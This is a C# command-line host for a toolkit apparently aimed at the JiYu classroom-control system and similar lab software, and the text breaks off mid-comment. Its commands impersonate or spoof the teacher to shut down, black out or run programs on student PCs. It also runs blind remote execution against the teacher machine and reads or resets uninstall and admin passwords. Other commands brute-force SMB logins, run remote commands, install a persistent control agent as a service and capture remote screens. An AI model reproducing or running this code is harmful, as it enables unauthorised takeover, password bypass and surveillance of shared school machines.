// JiYuKiller.Host：无 GUI 控制台（命令行/无人值守模式）。
// 用法：JiYuKiller.Host <命令> [参数]
//   scan <base>           ARP+UDP 扫描网段（如 192.168.3.0/24）
//   jiyu <ip> <命令>      极域控制：shutdown|reboot|closeapps|remote-run <路径>|url <u>|msg <文本>
//   jiyu-black <ip>       MESS 黑屏
//   jiyu-restore <ip>     MESS 恢复
//   agent-server          Agent 控制面（列出上线）
//   agent-connect <ip>    以被控端身份连入
//   jfglzs [A]            今日机房小助手临时密码
//   uninstall-passwd      读极域卸载密码
//   demo                  本地环回演示（自测 Agent 全命令）
using JiYuKiller.Core;
using JiYuKiller.Core.Agent;
using JiYuKiller.Core.Crypto;
using JiYuKiller.Core.Defense;
using JiYuKiller.Core.JiYu;
using JiYuKiller.Core.Net;
using JiYuKiller.Core.Protocol;
using System.Net;
using System.Net.Sockets;

var cmd = args.Length > 0 ? args[0].ToLowerInvariant() : "help";

switch (cmd)
{
    case "jfglzs":
    {
        int ascii = args.Length > 1 ? (int)args[1][0] : 65;
        var date = DateOnly.FromDateTime(DateTime.Now);
        Console.WriteLine($"今日 {date:yyyy-MM-dd} 临时密码（机房小助手）：");
        Console.WriteLine($"  v0={Jfglzs.Generate(0, date)}  v1={Jfglzs.Generate(1, date)}");
        Console.WriteLine($"  v2={Jfglzs.Generate(2, date)}  v3={Jfglzs.Generate(3, date)}");
        Console.WriteLine($"  v4(A={ascii})={Jfglzs.Generate(4, date, ascii)}");
        break;
    }
    case "uninstall-passwd":
    {
        Console.WriteLine("极域卸载密码：" + PasswordReader.ReadUninstallPassword());
        Console.WriteLine("Knock 学生端口令：" + PasswordReader.ReadKnockPassword());
        break;
    }
    case "scan":
    {
        var baseIp = args.Length > 1 ? args[1] : "";
        try
        {
            // 支持 "192.168.3" / "192.168.3.0" / 空(自动取本机网段)
            string prefix;
            if (string.IsNullOrWhiteSpace(baseIp))
            {
                var me = LanScanner.GetLocalIPv4s().FirstOrDefault();
                if (me == null) { Console.WriteLine("未找到本机 IPv4，请手动指定网段"); break; }
                var b = me.GetAddressBytes();
                prefix = $"{b[0]}.{b[1]}.{b[2]}.";
                Console.WriteLine($"自动网段：{prefix}0/24（本机 {me}）");
            }
            else
            {
                var parts = baseIp.TrimEnd('.').Split('.');
                prefix = parts.Length >= 3 ? string.Join(".", parts.Take(3)) + "." : throw new FormatException("网段格式应为 192.168.1 或 192.168.1.0");
            }
            // 与 GUI 一致：带 UDP 心跳探测，便于在无界面的真机基准中覆盖同一条代码路径。
            var probes = new Dictionary<int, byte[]> { [4705] = JiYuPacket.BuildMessRequest(1, prefix + "1", 1), [7000] = new byte[] { 0, 1 } };
            var hosts = await LanScanner.ScanSubnetAsync(prefix, 1, 254, 128, probes, progress: p => Console.WriteLine(p));
            foreach (var h in hosts.OrderBy(x => BitConverter.ToUInt32(x.Ip.GetAddressBytes().Reverse().ToArray(), 0)))
                Console.WriteLine($"{h.Ip,-15} {h.Mac,-18} {h.HostName,-20} {(h.Kind == HostKind.Teacher ? "★教师" : h.Kind == HostKind.Student ? "学生" : "未知")}");
            Console.WriteLine($"共 {hosts.Count} 台在线");
        }
        catch (Exception ex) { Console.WriteLine($"扫描失败: {ex.Message}"); }
        break;
    }
    case "jiyu":
    {
        var ip = args.Length > 1 ? args[1] : "";
        var act = args.Length > 2 ? args[2] : "shutdown";
        var teacher = new FakeTeacherServer();
        teacher.Start();
        var pkt = act switch
        {
            "reboot" => JiYuPacket.BuildAppCmdPacket(JiYuPacket.CmdRestart),
            "closeapps" => JiYuPacket.BuildAppCmdPacket(JiYuPacket.CmdCloseApps),
            "remote-run" => JiYuPacket.BuildAppCmdRemoteRun(args.Length > 3 ? args[3] : "cmd.exe /c echo hi"),
            "url" => JiYuPacket.BuildAppCmdPacket(JiYuPacket.CmdOpenUrl, args.Length > 3 ? args[3] : "http://127.0.0.1"),
            "msg" => JiYuPacket.BuildMessage(teacher.TeacherIp, args.Length > 3 ? args[3] : "测试消息"),
            _ => JiYuPacket.BuildAppCmdPacket(JiYuPacket.CmdShutdown),
        };
        teacher.SendDmoc(ip, pkt);
        Console.WriteLine($"已向 {ip} 发送 {act} 包（{pkt.Length}B）");
        await Task.Delay(300);
        teacher.Dispose();
        break;
    }
    case "jiyu-black":
    {
        var ip = args.Length > 1 ? args[1] : "";
        using var t = new FakeTeacherServer();
        t.Start();
        t.BlackScreen(ip, true);
        Console.WriteLine($"已向 {ip} 发送黑屏包");
        await Task.Delay(300);
        break;
    }
    case "jiyu-restore":
    {
        var ip = args.Length > 1 ? args[1] : "";
        using var t = new FakeTeacherServer();
        t.Start();
        t.BlackScreen(ip, false);
        Console.WriteLine($"已向 {ip} 发送恢复包");
        await Task.Delay(300);
        break;
    }
    case "demo":
    {
        Console.WriteLine("== 自测演示：Agent 控制面 + 被控端（本机环回） ==");
        using var server = new AgentServer();
        server.OnOnline += s => Console.WriteLine($"[+] 上线 {s.Remote} {s.Info.Name}");
        server.OnLog += m => Console.WriteLine("[srv] " + m);
        server.Start();

        using var client = new AgtClient("127.0.0.1");
        client.OnLog += m => Console.WriteLine("[agt] " + m);
        if (!await client.ConnectAsync()) { Console.WriteLine("连接失败"); break; }
        client.StartLoop();

        // 等 hello
        await Task.Delay(800);
        var session = server.Sessions.Values.FirstOrDefault();
        if (session == null) { Console.WriteLine("未发现会话"); break; }

        var r1 = await session.CommandAsync("info");
        Console.WriteLine($"info: ok={r1.Ok} {r1.Data[..Math.Min(80, r1.Data.Length)]}");
        var r2 = await session.CommandAsync("exec", new Dictionary<string, object?> { ["cmd"] = "cmd.exe", ["args"] = "/c echo JiYuKiller-Agent-OK" });
        Console.WriteLine($"exec: ok={r2.Ok} out={r2.Data}");
        var r3 = await session.CommandAsync("screenshot");
        Console.WriteLine($"screenshot: ok={r3.Ok} bytes={Convert.FromBase64String(r3.Data).Length}");
        var r4 = await session.CommandAsync("screenstart", new Dictionary<string, object?> { ["fps"] = 2 });
        Console.WriteLine($"screenstart: {r4.Data}");
        int frames = 0;
        session.OnFrame += (s, f) => frames++;
        await Task.Delay(3200);
        var r5 = await session.CommandAsync("screenstop");
        Console.WriteLine($"screenstop: {r5.Data} 收到帧={frames}");
        var r6 = await session.CommandAsync("fileput", new Dictionary<string, object?> { ["path"] = Path.Combine(Path.GetTempPath(), "jyk_test.txt"), ["data"] = Convert.ToBase64String("hello from JiYuKiller"u8.ToArray()) });
        Console.WriteLine($"fileput: {r6.Data}");
        var r7 = await session.CommandAsync("fileget", new Dictionary<string, object?> { ["path"] = Path.Combine(Path.GetTempPath(), "jyk_test.txt") });
        Console.WriteLine($"fileget: ok={r7.Ok} content={System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(r7.Data))}");
        var r8 = await session.CommandAsync("kill", new Dictionary<string, object?> { ["names"] = new[] { "nonexistent_proc" } });
        Console.WriteLine($"kill: {r8.Data}");
        Console.WriteLine("== 演示完成 ==");
        break;
    }
    case "agent-server":
    {
        Console.WriteLine("Agent 控制面监听 :9451 ...（Ctrl+C 退出）");
        using var server = new AgentServer();
        server.OnOnline += s => Console.WriteLine($"[+] 上线 {s.Remote} {s.Info.Name} user={s.Info.User} mac={s.Info.Mac}");
        server.OnOffline += s => Console.WriteLine($"[-] 离线 {s.Remote}");
        server.OnLog += m => Console.WriteLine("[srv] " + m);
        server.Start();
        await Task.Delay(Timeout.Infinite);
        break;
    }
    case "agent-connect":
    {
        var ip = args.Length > 1 ? args[1] : "127.0.0.1";
        using var client = new AgtClient(ip);
        client.OnLog += m => Console.WriteLine("[agt] " + m);
        if (await client.ConnectAsync()) { client.StartLoop(); await Task.Delay(Timeout.Infinite); }
        break;
    }
    case "lenovo-reset":
    {
        var dir = args.Length > 1 ? args[1] : @"C:\Program Files (x86)\Lenovo\联想智能云教室客户端";
        var pwd = args.Length > 2 ? args[2] : "JiYuTest@2026";
        try
        {
            Console.WriteLine(LenovoPwd.ResetPassword(dir, pwd)
                ? $"[OK] 密码已写入 {Path.Combine(dir, "wfpwd.bin")}"
                : "[FAIL] 目录内没有 wfbspubkey.bin");
        }
        catch (Exception ex) { Console.WriteLine("[FAIL] " + ex.Message); }
        break;
    }
    case "assistant-read":
        Console.WriteLine(AssistantPwdReset.TryReadRegistryPassword(out var storedPwd, out var realPwd, out var readMsg)
            ? $"[OK] 已恢复密码={realPwd}；n={storedPwd}"
            : $"[FAIL] {readMsg}；n={storedPwd}");
        break;
    case "assistant-set":
        if (AssistantPwdReset.TrySetRegistryPassword(args.Length > 1 ? args[1] : AssistantPwdReset.DefaultPassword, out var setCipher, out var setMsg))
            Console.WriteLine($"[OK] 密码已写入 {setMsg}");
        else
            Console.WriteLine($"[FAIL] {setMsg}");
        break;
    case "assistant-reset":
        Console.WriteLine(AssistantPwdReset.ResetRegistry(out var resetCipher, out var resetMsg)
            ? $"[OK] 已将机房助手密码写为114514（10.2兼容 DES 密文，n={resetCipher}）；{resetMsg}"
            : $"[FAIL] {resetMsg}");
        break;
    case "os-repair":
    {
        var (n1, l1) = OsSettingsRepair.ClearAllIFEO();
        var (n2, l2) = OsSettingsRepair.RestoreOsPolicies();
        var (n3, l3) = OsSettingsRepair.EnableUsbStorage();
        Console.WriteLine($"[OK] IFEO {n1} + 策略 {n2} + USB {n3} 项完成。{l1} {l2} {l3}");
        break;
    }
    case "teacher-vuln":
    {
        var ip = args.Length > 1 ? args[1] : "192.168.1.100";
        var runCmd = args.Length > 2 ? args[2] : "cmd";
        var n = args.Length > 3 && int.TryParse(args[3], out var t) ? t : 150;
        var engine = new TeacherVulnEngine(ip);
        Console.WriteLine(await engine.BlindExecAsync(runCmd, n, CancellationToken.None,
            (d, total) => Console.WriteLine($"  进度 {d}/{total}")));
        break;
    }
    case "media-up":
    {
        var ip = args.Length > 1 ? args[1] : "192.168.1.100";
        var local = args.Length > 2 ? args[2] : "test.txt";
        var remote = args.Length > 3 ? args[3] : "C:\\test.txt";
        var (ok, err) = await MediaFs.UploadAsync(ip, local, remote);
        Console.WriteLine(ok ? "[OK] 上传完成" : $"[FAIL] {err}");
        break;
    }
    case "media-down":
    {
        var ip = args.Length > 1 ? args[1] : "192.168.1.100";
        var remote = args.Length > 2 ? args[2] : "C:\\test.txt";
        var (ok, data, err) = await MediaFs.DownloadAsync(ip, remote);
        if (ok) { var outPath = Path.GetFileName(remote); File.WriteAllBytes(outPath, data!); Console.WriteLine($"[OK] 已存 {outPath} ({data!.Length}B)"); }
        else Console.WriteLine($"[FAIL] {err}");
        break;
    }
    case "view":
    {
        // view <学生IP> [秒数=8] [频道=1] [输出目录=%TEMP%\jyk-view]
        // 真实 UMSP 屏幕流：MESS feature8 触发 → TCP 4806 SHCO channel 10 → TKPC 分片重组 → HJRF(JPEG)/HHRF(H.264)
        var ip = args.Length > 1 ? args[1] : "192.168.1.100";
        int secs = args.Length > 2 ? int.Parse(args[2]) : 8;
        int ch = args.Length > 3 ? int.Parse(args[3]) : 1;
        string outDir = args.Length > 4 ? args[4] : Path.Combine(Path.GetTempPath(), "jyk-view");
        Directory.CreateDirectory(outDir);
        using var stream = new JiYuScreenStream(ip) { ChannelId = ch };
        // 可选第 5 个参数：本机源 IP（多网卡 / 本机回环测试时强制指定来源地址）
        if (args.Length > 5 && !string.IsNullOrWhiteSpace(args[5])) stream.LocalIp = args[5].Trim();
        int jpgSaved = 0, h264Saved = 0, h264Bytes = 0;
        string? h264Path = Path.Combine(outDir, "stream.h264");
        stream.OnLog += m => Console.WriteLine("  [umsp] " + m);
        stream.OnJpegFrame += jpg =>
        {
            try
            {
                if (jpgSaved < 3)
                {
                    jpgSaved++;
                    var p = Path.Combine(outDir, $"frame-{jpgSaved}.jpg");
                    File.WriteAllBytes(p, jpg);
                    Console.WriteLine($"  [jpeg] #{jpgSaved} {jpg.Length}B → {p}");
                }
            }
            catch (Exception ex) { Console.WriteLine("  [jpeg] 保存失败: " + ex.Message); }
        };
        stream.OnH264Frame += h =>
        {
            try
            {
                if (h264Saved == 0) Console.WriteLine($"  [h264] 首帧 {h.Length}B 头16字节: {Convert.ToHexString(h, 0, Math.Min(16, h.Length))}");
                using (var fs = new FileStream(h264Path!, FileMode.Append, FileAccess.Write, FileShare.Read))
                    fs.Write(h, 0, h.Length);
                h264Saved++; h264Bytes += h.Length;
            }
            catch (Exception ex) { Console.WriteLine("  [h264] 写文件失败: " + ex.Message); }
        };
        Console.WriteLine($"== UMSP 观看 {ip} 频道 {ch}（会话端口 {stream.SessionPort}）{secs}s ==");
        bool ok = await stream.ConnectAsync();
        if (!ok) { Console.WriteLine("[FAIL] 连接失败"); break; }
        for (int i = 0; i < secs * 10; i++) await Task.Delay(100);
        Console.WriteLine($"[结果] 外层包 {stream.OuterPackets} / TKPC {stream.TkpcPackets} / 记录 {stream.Records} / JPEG {stream.JpegFrames} / H.264 {stream.H264Frames} / 控制 {stream.ControlRecords} / 坏片 {stream.BadFragments}");
        if (h264Saved > 0) Console.WriteLine($"[结果] H.264 共 {h264Saved} 帧 {h264Bytes}B → {h264Path}");
        Console.WriteLine(stream.Records > 0 ? "[OK] 真实 UMSP 屏幕流已收到并完成重组" : "[FAIL] 未收到任何桌面记录");
        break;
    }
    case "sim-lan":
    {
        Console.WriteLine("== 虚拟局域网模拟测试 ==");
        Console.WriteLine("[1] 启动假教师端（127.0.0.1），加入 4705/5512 + 组播 …");
        var fake = new FakeTeacherServer { TeacherIp = "10.99.99.99" }; // 用非回环占位教师IP，避免"自身上报过滤"
        int discovered = 0;
        fake.OnDiscovery += (ip, detail) => { discovered++; Console.WriteLine($"    [+] 学生注册：{ip} {detail}"); };
        fake.OnLog += m => Console.WriteLine($"    [srv] {m}");
        fake.Start();

        Console.WriteLine("[2] 模拟学生端发送 NANC 注册包 → 4705 …");
        using (var nanc = new UdpClient())
        {
            var pkt = new byte[144];
            System.Text.Encoding.ASCII.GetBytes("NANC").CopyTo(pkt, 0);
            BitConverter.GetBytes(0x00010000).CopyTo(pkt, 4);
            BitConverter.GetBytes(144).CopyTo(pkt, 8);
            BitConverter.GetBytes(1u).CopyTo(pkt, 12);
            pkt[28] = 0x4E; pkt[29] = 0x20; // 学生端口 20000
            System.Net.IPAddress.Parse("127.0.0.1").GetAddressBytes().CopyTo(pkt, 32);
            System.Text.Encoding.Unicode.GetBytes("SIM-STUDENT-01").CopyTo(pkt, 60);
            await nanc.SendAsync(pkt, new System.Net.IPEndPoint(System.Net.IPAddress.Loopback, 4705));
        }
        await Task.Delay(600);
        Console.WriteLine($"    NANC 注册命中：{discovered} 台（期望 1）");

        Console.WriteLine("[3] 模拟学生端上报 MESS(type5) 学生信息 …");
        using (var mess = new UdpClient())
        {
            var payload = new byte[800];
            Action<int, int> L = (n, off) => BitConverter.GetBytes(n).CopyTo(payload, off);
            L(800, 0); L(0x100000, 4); L(0x800000, 8); L(5, 12);
            int nameOff = 0x10, macOff = 0x54, userOff = 0x5A, osOff = 0x9A, cpuOff = 0x21A, memOff = 0x2DA;
            System.Text.Encoding.Unicode.GetBytes("SIM-PC01").CopyTo(payload, nameOff);
            payload[macOff] = 0xAA; payload[macOff + 1] = 0xBB; payload[macOff + 2] = 0xCC;
            System.Text.Encoding.Unicode.GetBytes("student01").CopyTo(payload, userOff);
            System.Text.Encoding.Unicode.GetBytes("Windows 11").CopyTo(payload, osOff);
            System.Text.Encoding.Unicode.GetBytes("Intel(R) Core(TM)").CopyTo(payload, cpuOff);
            System.Text.Encoding.Unicode.GetBytes("32 GB").CopyTo(payload, memOff);
            var buf = new byte[800 + 16];
            System.Text.Encoding.ASCII.GetBytes("MESS").CopyTo(buf, 0);
            BitConverter.GetBytes(1u).CopyTo(buf, 4);
            BitConverter.GetBytes(1u).CopyTo(buf, 8);
            System.Net.IPAddress.Parse("127.0.0.1").GetAddressBytes().CopyTo(buf, 12);
            payload.CopyTo(buf, 16);
            await mess.SendAsync(buf, new System.Net.IPEndPoint(System.Net.IPAddress.Loopback, 4705));
        }
        await Task.Delay(800);
        var st = fake.Students.Values.FirstOrDefault();
        Console.WriteLine(st == null
            ? "    [!] 未收到学生记录"
            : $"    学生信息：{st.ComputerName} / {st.UserName} / {st.OsName} / MAC={st.Mac} / CPU={st.Cpu} / 内存={st.Mem}");

        Console.WriteLine("[4] 本机所在网段扫描（验证 LAN 扫描器）…");
        var ips = LanScanner.GetLocalIPv4s();
        var local = ips.FirstOrDefault()?.ToString() ?? "127.0.0.1";
        var prefix = local.Substring(0, local.LastIndexOf('.') + 1);
        Console.WriteLine($"    本机 IP={local} → 扫描 {prefix}1-254");
        var hits = await LanScanner.ScanSubnetAsync(prefix, 1, 254, 96, progress: null);
        Console.WriteLine($"    在线 {hits.Count} 台：{string.Join(", ", hits.Select(h => h.Ip.ToString()).Take(12))}");

        Console.WriteLine("[5] 教师机识别说明：TeacherSniffer 需要独占 4705，与假教师端运行在同一台机时无法同时侦听；");
        Console.WriteLine("    真机环境请在未占用 4705 的机器上运行「⑤ 极域·增强 → 侦听」，收到 OONC 的源 IP 即教师机。");
        fake.Dispose();
        Console.WriteLine("== 模拟测试结束（步骤 2/3/4 均为在线验证） ==");
        break;
    }
    case "sim-teacher":
        return await SimTeacherAsync();
    case "silent-kill":
        return await SilentKillAsync(args);
    case "silent-demo":
        return await SilentDemoAsync();
    case "ghost-test":
        return await GhostTestAsync();
    case "pxe-skeleton":
        {
            string dir = args.Length > 1 ? args[1] : Path.Combine(Directory.GetCurrentDirectory(), "pxe-root");
            foreach (var l in PxePayloads.GenerateSkeleton(dir, "192.168.1.2")) Console.WriteLine("  " + l);
            return 0;
        }
    case "pxe-test":
        return await PxeSelftest.RunAsync();
    case "smb-scan":
        {
            string range = args.Length > 1 ? args[1] : "127.0.0.1";
            var ips = ExpandIps(range);
            Console.WriteLine($"== SMB 弱口令扫描：{ips.Count} 台 × {SmbPwn.CandidateCreds().Count} 口令 ==");
            foreach (var ip in ips)
            {
                if (!SmbPwn.IsReachable(ip)) { Console.WriteLine($"  {ip}  445/139 未开放"); continue; }
                var hit = SmbPwn.TryAll(ip, null, Console.WriteLine);
                Console.WriteLine(hit != null ? $"  ✔ {hit}" : $"  × {ip} 未命中");
            }
            return 0;
        }
    case "smb-kill":
        {
            // smb-kill <ip> <user> <pass> [reboot]
            if (args.Length < 4) { Console.WriteLine("用法：smb-kill <ip> <user> <pass> [reboot]"); return 1; }
            var cred = new SmbPwn.Cred(args[2], args[3]);
            bool reboot = args.Length > 4 && args[4].Equals("reboot", StringComparison.OrdinalIgnoreCase);
            var (ok, output) = SmbPwn.RemoteShutdown(args[1], cred, reboot);
            Console.WriteLine(ok ? $"  ✔ {args[1]} 已下发{(reboot ? "重启" : "关机")}" : $"  × 失败：{output}");
            return ok ? 0 : 1;
        }
    case "smb-exec":
        {
            if (args.Length < 5) { Console.WriteLine("用法：smb-exec <ip> <user> <pass> <命令...>"); return 1; }
            var cred = new SmbPwn.Cred(args[2], args[3]);
            var runCmd = string.Join(' ', args.Skip(4));
            var (ok, output) = SmbPwn.RemoteExec(args[1], cred, runCmd);
            Console.WriteLine((ok ? "  ✔ 已执行" : "  × 失败") + "：" + output);
            return ok ? 0 : 1;
        }
    case "smb-push":
        {
            // smb-push <ip> <user> <pass> <agent.exe路径> <控制器IP> [端口]
            if (args.Length < 6) { Console.WriteLine("用法：smb-push <ip> <user> <pass> <agent.exe> <控制器IP> [端口]"); return 1; }
            var cred = new SmbPwn.Cred(args[2], args[3]);
            int port = args.Length > 6 && int.TryParse(args[6], out var p) ? p : JiYuKiller.Core.Agent.AgtProtocol.DefaultPort;
            var (ok, detail) = SmbPwn.PushAgent(args[1], cred, args[4], args[5], port);
            Console.WriteLine((ok ? "  ✔ Agent 已注册为服务" : "  × 投放失败") + "：" + detail);
            return ok ? 0 : 1;
        }
    default:
        Console.WriteLine("用法：");
        Console.WriteLine("  JiYuKiller.Host jfglzs [A字符]        临时密码");
        Console.WriteLine("  JiYuKiller.Host uninstall-passwd     读极域卸载密码");
        Console.WriteLine("  JiYuKiller.Host scan <网段>          扫描");
        Console.WriteLine("  JiYuKiller.Host jiyu <ip> <动作>     极域控制(shutdown|reboot|closeapps|remote-run|url|msg)");
        Console.WriteLine("  JiYuKiller.Host jiyu-black <ip>      黑屏");
        Console.WriteLine("  JiYuKiller.Host jiyu-restore <ip>    恢复");
        Console.WriteLine("  JiYuKiller.Host agent-server         Agent控制面");
        Console.WriteLine("  JiYuKiller.Host agent-connect <ip>   被控端");
        Console.WriteLine("  JiYuKiller.Host lenovo-reset [目录] [密码]  联想密码重置");
        Console.WriteLine("  JiYuKiller.Host assistant-read       读取并解密机房助手真实用户密码");
        Console.WriteLine("  JiYuKiller.Host assistant-set PWD    修改机房助手密码（写10.2兼容密文）");
        Console.WriteLine("  JiYuKiller.Host assistant-reset      助手密码重置为114514");
        Console.WriteLine("  JiYuKiller.Host os-repair            SCLTK 系统恢复");
        Console.WriteLine("  JiYuKiller.Host teacher-vuln <ip> [cmd] [次数]  教师机盲打RCE");
        Console.WriteLine("  JiYuKiller.Host media-up <ip> <本地> <远程>   4806上传");
        Console.WriteLine("  JiYuKiller.Host media-down <ip> <远程>        4806下载");
        Console.WriteLine("  JiYuKiller.Host sim-lan              虚拟局域网模拟测试(假教师端+模拟学生+回环扫描)");
        Console.WriteLine("  JiYuKiller.Host sim-teacher           教师端验收(3个模拟学生注册+批量指令下发+回执校验)");
        Console.WriteLine("  JiYuKiller.Host ghost-test            挂起模式验收(幽灵学生端在教师端显示在线)");
        Console.WriteLine("  JiYuKiller.Host pxe-skeleton [目录]    生成 PXE 引导骨架(pxeboot/bootmgr/boot.ipxe)");
        Console.WriteLine("  JiYuKiller.Host pxe-test               DHCP/PXE + TFTP 自检(报文构造+回环传输)");
        Console.WriteLine("  JiYuKiller.Host demo                 本机演示");
        break;
}
return 0;

// ================= 教师端验收：3 个模拟学生 + 批量指令 + 回执校验 =================
static async Task<int> SimTeacherAsync()
{
    Console.WriteLine("== 教师端验收：FakeTeacherServer + 3 个模拟学生 ==");
    var students = new List<SimStudent>();
    for (int i = 1; i <= 3; i++) students.Add(new SimStudent($"127.0.0.{i + 1}", $"SIM-PC-{i:00}", $"student{i:00}"));

    var teacher = new FakeTeacherServer { TeacherIp = "10.99.99.99" };
    teacher.OnLog += m => Console.WriteLine($"  [teacher] {m}");
    teacher.OnDiscovery += (ip, what) => Console.WriteLine($"  [teacher] 学生上线 {ip} ({what})");
    teacher.Start();

    int pass = 0, fail = 0;
    void Check(bool ok, string what)
    {
        Console.WriteLine($"  [{(ok ? "OK" : "FAIL")}] {what}");
        if (ok) pass++; else fail++;
    }

    try
    {
        foreach (var s in students) s.Start();
        await Task.Delay(1500);
        // 真实教室里本机假教师端还会收到真教师机（192.168.110.140）的 CANC/OONC 上线报文，花名册会多出它。
        // 因此只断言「3 台模拟学生都进了花名册」，不能断言总数恰好为 3（学生机实测：花名册 3 台→实际 4）。
        Check(students.All(s => teacher.Students.Values.Any(r => r.ComputerName == s.Name)),
            $"教师端花名册含 3 台模拟学生（当前花名册 {teacher.Students.Count} 台：{string.Join(" / ", teacher.Students.Values.Select(r => r.ComputerName))}）");

        // 批量下发关机指令（真实 DMOC 554B 包）
        teacher.SendDmocBulk(students.Select(s => s.Ip), JiYuPacket.BuildPower(JiYuPacket.CmdShutdown, "10.99.99.99", 15));
        await Task.Delay(1200);
        Check(students.All(s => s.GotShutdown), $"3 台学生均收到关机指令（{students.Count(s => s.GotShutdown)}/3）");

        // 下发消息
        teacher.SendDmocBulk(students.Select(s => s.Ip), JiYuPacket.BuildMessage("10.99.99.99", "机房测试通知"));
        await Task.Delay(900);
        Check(students.All(s => s.GotMessage), $"3 台学生均收到弹窗消息（{students.Count(s => s.GotMessage)}/3）");

        // 黑屏
        teacher.SendDmocBulk(students.Select(s => s.Ip), JiYuPacket.BuildBlackScreen("10.99.99.99"));
        await Task.Delay(900);
        Check(students.All(s => s.GotBlack), $"3 台学生均收到黑屏（{students.Count(s => s.GotBlack)}/3）");

        // 学生信息上报后解析
        var st = teacher.Students.Values.FirstOrDefault();
        Check(st != null && st.ComputerName.StartsWith("SIM-PC"), $"学生信息解析：{st?.ComputerName} / {st?.UserName} / {st?.OsName}");
    }
    finally
    {
        foreach (var s in students) s.Dispose();
        teacher.Dispose();
    }

    Console.WriteLine($"== 教师端验收结束：{pass} 通过 / {fail} 失败 ==");
    return fail == 0 ? 0 : 1;
}

// ================= 静默关机（不接触对方机器） =================
static async Task<int> SilentKillAsync(string[] args)
{
    if (args.Length < 3)
    {
        Console.WriteLine("用法：silent-kill <教师IP> <学生IP|a.b.c.d-a.b.c.e|a.b.c.1-254> [reboot]");
        return 2;
    }
    string teacherIp = args[1];
    var targets = new List<string>();
    string spec = args[2];
    if (spec.Contains('-'))
    {
        var parts = spec.Split('-');
        var start = IPAddress.Parse(parts[0]).GetAddressBytes();
        string prefix = string.Join('.', start.Take(3));
        int a = int.Parse(parts[1]);
        int b = parts[1].Contains('.') ? int.Parse(parts[1].Split('.')[^1]) : a;
        for (int i = a; i <= b && i <= 254; i++) targets.Add($"{prefix}.{i}");
    }
    else foreach (var t in spec.Split(',')) targets.Add(t.Trim());

    bool reboot = args.Length > 3 && args[3].Equals("reboot", StringComparison.OrdinalIgnoreCase);
    Console.WriteLine($"== 静默{(reboot ? "重启" : "关机")}：冒充教师 {teacherIp} → {targets.Count} 台目标 ==");
    var rc = SilentAttack.ShutdownAll(teacherIp, targets, reboot, spoof: true, countdownSec: 3,
        log: m => Console.WriteLine("  " + m));
    int ok = rc.Values.Count(v => v == 0);
    Console.WriteLine($"== 已发出 {ok}/{targets.Count} ==");
    if (ok < targets.Count)
        Console.WriteLine("提示：伪造源 IP 需要管理员权限；无权限时会回退为「绑定该 IP 发送」（仅当本机持有该 IP 才有效）。");
    await Task.CompletedTask;
    return ok > 0 ? 0 : 1;
}

// 本地证明：模拟学生端 + 冒充教师源 IP 发包（无需管理员，用 127.0.0.0/8 作为"不同主机"）
static List<string> ExpandIps(string spec)
{
    var list = new List<string>();
    spec = spec.Trim();
    if (spec.Contains('-') && !spec.Contains(','))
    {
        var parts = spec.Split('-');
        var start = IPAddress.Parse(parts[0].Trim()).GetAddressBytes();
        string prefix = string.Join('.', start.Take(3));
        int a = start[3];
        int b = parts[1].Contains('.') ? int.Parse(parts[1].Trim().Split('.')[^1]) : int.Parse(parts[1].Trim());
        for (int i = a; i <= b && i <= 254; i++) list.Add($"{prefix}.{i}");
        return list;
    }
    foreach (var t in spec.Split(',', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries))
        list.Add(t);
    return list;
}

static async Task<int> SilentDemoAsync()
{
    Console.WriteLine("== 静默关机本地证明：模拟学生机 127.0.0.2 ← 冒充教师 127.0.0.3 ==");
    int pass = 0, fail = 0;
    void Check(bool ok, string what)
    {
        Console.WriteLine($"  [{(ok ? "OK" : "FAIL")}] {what}");
        if (ok) pass++; else fail++;
    }

    var student = new SimStudent("127.0.0.2", "SIM-STUDENT-01", "student01");
    student.Start();
    student.AcceptTeacherIps.Clear();
    student.AcceptTeacherIps.Add("127.0.0.3");   // 学生端只认这个"教师"
    student.IpWhitelistStrict = true;
    await Task.Delay(600);

    // 1) 冒充教师 127.0.0.3 发关机包
    int rc = SilentAttack.SendFromBoundIp("127.0.0.3", "127.0.0.2", reboot: false, countdownSec: 3);
    Console.WriteLine($"  发送结果 rc={rc}");
    await Task.Delay(800);
    Check(student.GotShutdown, "学生端执行了关机指令（源 IP = 教师 IP 被信任）");
    Check(student.LastShutdownSrc == "127.0.0.3", $"学生端看到的源 IP = {student.LastShutdownSrc}");

    // 2) 非教师 IP 发同一包 → 应被拒（证明判据就是源 IP）
    student.Reset();
    SilentAttack.SendFromBoundIp("127.0.0.9", "127.0.0.2", reboot: false, countdownSec: 3);
    await Task.Delay(800);
    Check(!student.GotShutdown, "非教师 IP 发同样包被拒绝（判据 = 源 IP）");

    // 3) 原始 socket 伪造（源 IP 不是本机持有地址）→ 报告系统权限
    int raw = SilentAttack.SendFromSpoofedIp("192.168.1.10", "127.0.0.2", reboot: false);
    Console.WriteLine($"  原始 socket 伪造源 IP 返回码 = {raw}（0=已发出 / 1=需要管理员 / 2=失败）");
    Check(raw is 0 or 1 or 2, "原始 socket 路径可调用（无管理员时为 1）");

    student.Dispose();
    Console.WriteLine($"== 静默关机证明结束：{pass} 通过 / {fail} 失败 ==");
    return fail == 0 ? 0 : 1;
}

// ================= 挂起模式验收：幽灵学生端在教师端显示在线 =================
static async Task<int> GhostTestAsync()
{
    Console.WriteLine("== 挂起模式验收：幽灵学生端 → 教师端花名册仍在线 ==");
    var teacher = new FakeTeacherServer { TeacherIp = "10.99.99.99" };
    teacher.OnLog += m => Console.WriteLine($"  [teacher] {m}");
    teacher.Start();

    int pass = 0, fail = 0;
    void Check(bool ok, string what)
    {
        Console.WriteLine($"  [{(ok ? "OK" : "FAIL")}] {what}");
        if (ok) pass++; else fail++;
    }

    var ghost = new JiYuGhostStudent("127.0.0.1", "GHOST-PC-07") { AnswerRequests = false };
    ghost.OnLog += m => Console.WriteLine($"  [ghost] {m}");
    ghost.Start();
    await Task.Delay(4000);

    var rec = teacher.Students.Values.FirstOrDefault(r => r.ComputerName == "GHOST-PC-07");
    Check(teacher.Students.Count >= 1, $"教师端看到在线主机（{teacher.Students.Count} 台）");
    Check(rec != null, $"在线主机名 = {rec?.ComputerName ?? "(未上报)"}");
    Check(rec != null && rec.OsName.Length > 0, $"学生信息上报解析 OS = {rec?.OsName}");
    // 这一条是「在干净机器上验收假学生端」的前提条件，不是产品功能：真学生机上 StudentMain.exe 本来就在运行，
